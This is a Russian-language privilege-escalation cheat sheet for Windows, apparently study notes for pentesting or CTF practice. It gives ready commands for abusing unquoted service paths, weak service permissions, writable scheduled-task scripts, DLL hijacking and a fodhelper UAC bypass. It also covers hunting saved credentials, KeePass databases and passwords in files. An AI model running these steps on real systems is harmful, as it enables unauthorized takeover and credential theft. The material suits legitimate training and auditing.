# Medium 05: Эскалация привилегий Windows — средний уровень

## Философия
На medium-уровне ищем неправильные права на службы, задачи планировщика и сохранённые учётные данные — это не требует эксплойтов ядра, только внимательности к конфигурации.

---

## 1. Unquoted Service Path

```powershell
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\Windows\\"
```
Если путь вроде `C:\Program Files\Vulnerable App\service.exe` без кавычек:
```powershell
# Windows пытается запустить по очереди:
# C:\Program.exe
# C:\Program Files\Vulnerable.exe
# C:\Program Files\Vulnerable App\service.exe

# Проверяем права на промежуточные папки
icacls "C:\Program Files\"
```
Если есть право записи в любую из промежуточных папок — подкладываем туда `Program.exe` (msfvenom payload), перезапускаем службу.

---

## 2. Слабые права на файл службы (можно подменить бинарник)

```powershell
icacls "C:\path\to\service.exe"
```
Если у текущего пользователя `(F)`/`(M)`/`(W)`:
```powershell
copy payload.exe "C:\path\to\service.exe"
sc stop <service_name>
sc start <service_name>
```

---

## 3. Слабые права на саму службу (можно менять конфигурацию)

```powershell
# Sysinternals AccessChk
accesschk.exe -uwcqv "текущий_пользователь" *
```
Если есть право `SERVICE_ALL_ACCESS` или `SERVICE_CHANGE_CONFIG`:
```powershell
sc config <service_name> binpath= "C:\payload.exe"
sc start <service_name>
```

---

## 4. Задачи планировщика (Scheduled Tasks)

```powershell
schtasks /query /fo LIST /v
```
Ищем задачи, запускаемые от SYSTEM/администратора, ссылающиеся на скрипт или файл, доступный на запись:
```powershell
icacls "C:\path\to\scheduled_script.ps1"
```
Если доступно — дописываем reverse shell в скрипт и ждём срабатывания задачи по расписанию.

---

## 5. Сохранённые учётные данные

```powershell
cmdkey /list                                        # сохранённые Windows-креды
reg query HKCU\Software\SimonTatham\PuTTY\Sessions    # сохранённые PuTTY-сессии
Get-ChildItem -Path C:\ -Include *.kdbx -Recurse -ErrorAction SilentlyContinue   # KeePass-базы
```
**Автологин в реестре:**
```powershell
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
```

---

## 6. Поиск паролей в файлах

```powershell
findstr /si password *.txt *.ini *.config *.xml 2>nul
dir /s /b *pass* *.config *.xml 2>nul
Get-ChildItem -Recurse -Include *.txt,*.config,*.xml | Select-String -Pattern "password"
```

---

## 7. DLL Hijacking (базовый уровень)

**Ситуация:** приложение ищет DLL сначала в своей рабочей директории.
```powershell
# Проверить, какие DLL приложение пытается загрузить (Process Monitor, фильтр по NAME NOT FOUND)
```
Если есть запись в рабочую директорию приложения — подложить вредоносную DLL с ожидаемым именем и экспортируемыми функциями-заглушками, оборачивающими payload.

---

## 8. Токены и повышение через RunAs/UAC bypass (базовый)

```powershell
# Проверка типа маркера UAC
whoami /groups | findstr "Mandatory Label"
```
Если Medium Integrity, а не High — многие простые UAC bypass техники (fodhelper, computerdefaults) могут сработать без эксплойта:
```powershell
# fodhelper UAC bypass (пример логики)
reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /d "C:\payload.exe" /f
reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /v "DelegateExecute" /f
fodhelper.exe
```

---

## Чек-лист medium-уровня по Windows PrivEsc
```
1. Unquoted service path → wmic service get
2. Права на файл службы → icacls
3. Права на саму службу → accesschk.exe
4. Scheduled Tasks с записываемым скриптом
5. cmdkey /list, PuTTY-сессии, KeePass-базы
6. Поиск паролей в текстовых/конфигурационных файлах
7. DLL Hijacking при наличии прав записи в рабочую директорию
8. UAC bypass при Medium Integrity Level
```
